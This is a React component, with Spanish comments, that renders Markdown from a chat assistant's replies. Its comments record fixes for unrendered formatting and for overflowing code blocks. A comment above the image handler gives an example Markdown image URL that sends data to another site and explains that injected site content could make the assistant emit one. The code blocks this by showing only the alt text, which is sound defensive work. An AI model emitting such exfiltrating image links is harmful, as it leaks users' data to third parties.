'use client';

import ReactMarkdown, { type Components } from 'react-markdown';

/**
 * Renderiza el Markdown de una respuesta del asistente (negritas, viñetas,
 * numeración, párrafos — ver la regla "Formato" de CHAT_SYSTEM_PROMPT) dentro
 * de la burbuja de chat. Bug real encontrado (2026-09-15, reportado por el
 * usuario: "Las respuestas tienen mal formato, no es nada legible"): la
 * burbuja mostraba el texto de la respuesta tal cual (`{text}` en un `<div>`
 * de React) — nunca se parseaba el Markdown, así que los asteriscos/guiones
 * de negrita/viñeta se veían literales en pantalla en vez de renderizarse.
 * Estilos compactos escritos a mano (sin `@tailwindcss/typography`, pensado
 * para una burbuja chica `text-sm`, no un artículo completo) — solo los
 * elementos que CHAT_SYSTEM_PROMPT realmente le pide usar al modelo.
 */
const MARKDOWN_COMPONENTS: Components = {
  p: ({ children }) => <p className="mb-2 last:mb-0">{children}</p>,
  ul: ({ children }) => <ul className="mb-2 list-disc space-y-0.5 pl-4 last:mb-0">{children}</ul>,
  ol: ({ children }) => <ol className="mb-2 list-decimal space-y-0.5 pl-4 last:mb-0">{children}</ol>,
  li: ({ children }) => <li>{children}</li>,
  strong: ({ children }) => <strong className="font-semibold">{children}</strong>,
  em: ({ children }) => <em className="italic">{children}</em>,
  code: ({ children }) => <code className="break-all rounded bg-background/60 px-1 py-0.5 text-xs">{children}</code>,
  // Bug real encontrado (2026-09-15, reportado por el usuario con captura:
  // "corrige este bug, el texto fuera del cuadro de chat"): un bloque de
  // código con comillas triples (ej. un selector largo en una sola línea)
  // se renderiza como <pre><code>, y <pre> por default tiene
  // `white-space: pre` SIN wrap — el texto se salía de la burbuja en vez de
  // ajustarse. `whitespace-pre-wrap` + `break-all` fuerza el ajuste de línea
  // aun sin espacios donde cortar, y `overflow-x-auto` es la red de
  // seguridad si igual no alcanza.
  pre: ({ children }) => (
    <pre className="mb-2 overflow-x-auto whitespace-pre-wrap break-all rounded bg-background/60 p-2 text-xs last:mb-0">
      {children}
    </pre>
  ),
  h1: ({ children }) => <p className="mb-2 text-base font-semibold last:mb-0">{children}</p>,
  h2: ({ children }) => <p className="mb-2 font-semibold last:mb-0">{children}</p>,
  h3: ({ children }) => <p className="mb-2 font-semibold last:mb-0">{children}</p>,
  a: ({ href, children }) => (
    <a href={href} target="_blank" rel="noopener noreferrer" className="underline underline-offset-2">
      {children}
    </a>
  ),
  // Una imagen la carga el navegador sola: si una respuesta influida por el
  // contenido de un sitio incluyera `![](https://otro-sitio/?datos=...)`, se
  // filtrarían datos sin que nadie haga clic. Se muestra solo su texto.
  img: ({ alt }) => (alt ? <span>{alt}</span> : null),
};

export function ChatMessageMarkdown({ text }: { text: string }) {
  return <ReactMarkdown components={MARKDOWN_COMPONENTS}>{text}</ReactMarkdown>;
}
